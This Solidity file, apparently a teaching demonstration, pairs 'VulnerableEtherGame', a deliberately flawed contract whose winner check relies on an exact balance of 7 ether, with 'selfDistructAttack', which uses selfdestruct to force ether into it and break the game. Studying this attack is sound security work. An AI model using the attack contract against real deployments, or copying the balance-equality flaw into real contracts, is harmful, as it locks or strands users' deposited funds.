// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

contract VulnerableEtherGame{
    uint256 public constant TARGET_AMOUNT = 7 ether;
    address public winner;

    function depost() external payable {
        require(msg.value == 1 ether, "Deposit 1 ether");
        if(address(this).balance == TARGET_AMOUNT){
            winner = msg.sender;
        }
    }

    function claimRewar() external {
        require(msg.sender==winner,"Not Winner");
        (bool ok,)=payable (msg.sender).call{value:address(this).balance}("");
        require(ok,"Transfer Failed");
    }
    
}

contract selfDistructAttack{
    
    constructor() payable {}
    receive() external payable { }

    function attack(address _victim) public {
         selfdestruct(payable(_victim));
    }
}

